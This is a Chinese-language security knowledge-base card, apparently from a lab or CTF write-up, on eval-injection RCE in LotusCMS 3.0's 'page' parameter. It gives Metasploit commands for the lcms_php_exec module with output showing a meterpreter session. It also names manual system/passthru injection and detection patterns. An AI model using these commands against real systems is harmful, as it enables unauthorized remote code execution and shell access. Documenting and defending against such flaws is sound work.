---
id: web-php-rce-lotuscms-3-page-param-eval-msf-lcms-php-exec
title: LotusCMS 3.0 page 参数 eval 注入 RCE：MSF exploit/multi/http/lcms_php_exec 自动探测 /cms/index.php?page=index 后投递 stage 拿 meterpreter
type: scenario
domain: web
path: web/php/rce
technique: lotuscms-page-param-eval-injection-rce
tags:
- php
- rce
- lotuscms
- cms
- eval
- injection
- metasploit
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1378
  verified_at: '2026-12-18T19:56:42+08:00'
  notes: '已对照原文与截图核对：/cms/ 页面署名 LotusCMS，msf exploit/multi/http/lcms_php_exec set uri /cms/ 后输出 Using found page param: /cms/index.php?page=index、Sending stage (38247 bytes)、php/linux meterpreter，均与截图一致；原文未写版本号，卡片未设 affected_versions 正确；dedup 复查无同产品候选（其余 CMS eval 注入卡为 related，不同产品）；关联卡 [[web-php-rce-drupal-cve-2018-7600-drupalgeddon2]] 存在且已 verified。'
url: /docs/web/php/rce/web-php-rce-lotuscms-3-page-param-eval-msf-lcms-php-exec/
draft: false
kb_aliases:
- LotusCMS 3.0 RCE
- lcms_php_exec
- LotusCMS page eval 注入
- cms index.php?page= eval
- LotusCMS getshell
---

## 一句话结论

旧版 LotusCMS 3.0 的 `index.php?page=` 参数会被代入 PHP 代码求值（eval 型注入）；Metasploit 模块 `exploit/multi/http/lcms_php_exec` 自动探测页面参数（原文输出 `Using found page param: /cms/index.php?page=index`），注入 payload 并投递 38247 字节 stage，直接在目标上打开 PHP meterpreter 会话。

## 原理

- **入口**：LotusCMS 的前端入口 `index.php` 用 `page` 参数选择页面；该参数被拼接进 `eval`/动态代码求值的路由逻辑里，没有做过滤或白名单，因此可通过闭合/追加 PHP 语句执行任意代码（经典的 LotusCMS 3.0 eval 注入）。
- **利用自动化**：MSF `exploit/multi/http/lcms_php_exec` 对目标 URI 发请求、自动找出 `page` 参数（输出 "Using found page param: /cms/index.php?page=index"），随后把 PHP stage（base64 编码的 meterpreter）注入并连接，得到 `php/linux` meterpreter（返回的 `sysinfo` 显示 Linux 3.13.0-32-generic）。
- **为什么成立**：`page` 值是代码而非数据，被 eval 后即 PHP 代码执行；与版本无关的其它 LotusCMS 补丁可能修复该入口。

## 触发条件

- 目标运行 LotusCMS 3.0（旧版本，常见路径 `/cms/`）。
- `index.php?page=` 可达（无需认证）。
- PHP 允许 eval；目标可回连攻击者（或反向 meterpreter 被允许）。

## 利用步骤

1. 目录扫描发现 `/cms/`，页面署名 LotusCMS（Power by LotusCMS）。
2. 启动 msfconsole：`use exploit/multi/http/lcms_php_exec`；`set rhost <target>`；`set uri /cms/`；`exploit`。
3. 模块自动找到 page 参数、发 stage，opened meterpreter session。
4. `shell` 后执行命令；后续结合内核提权/可写脚本提权。

## PoC

```text
msf > use exploit/multi/http/lcms_php_exec
msf exploit(multi/http/lcms_php_exec) > set rhost <target>
msf exploit(multi/http/lcms_php_exec) > set uri /cms/
msf exploit(multi/http/lcms_php_exec) > exploit

[*] Using found page param: /cms/index.php?page=index
[*] Sending stage (38247 bytes) to <target>
[*] Meterpreter session opened (php/linux)
```

## 变体与关联

- 同篇相关的其它 CMS/服务 RCE：[[web-php-rce-drupal-cve-2018-7600-drupalgeddon2]]（Drupalgeddon2 的 msf 利用同样自动打点）。
- 变体：若 msf 模块不可用，可直接对 `page` 参数手工注入 PHP 代码（如 `system`/`passthru`）。
- 边界：补丁/新版 LotusCMS、`page` 参数被白名单限制时失效；（原文只展示了 msf 利用结果，未给源码级分析，机理按公开漏洞说明概括，confidence medium）。

## 检测与防御

- 升级/移除 LotusCMS 3.0；不要把用户可控参数拼进 eval。
- 检测：`index.php?page=` 中出现引号、括号、`eval`/`system`/`base64_decode` 等 PHP 代码特征；对 `/cms/index.php?page=` 的异常请求告警。
- 加固：WAF 拦截 page 参数中的 PHP 语法；限制出站连接（阻断反连）；PHP `disable_functions`。
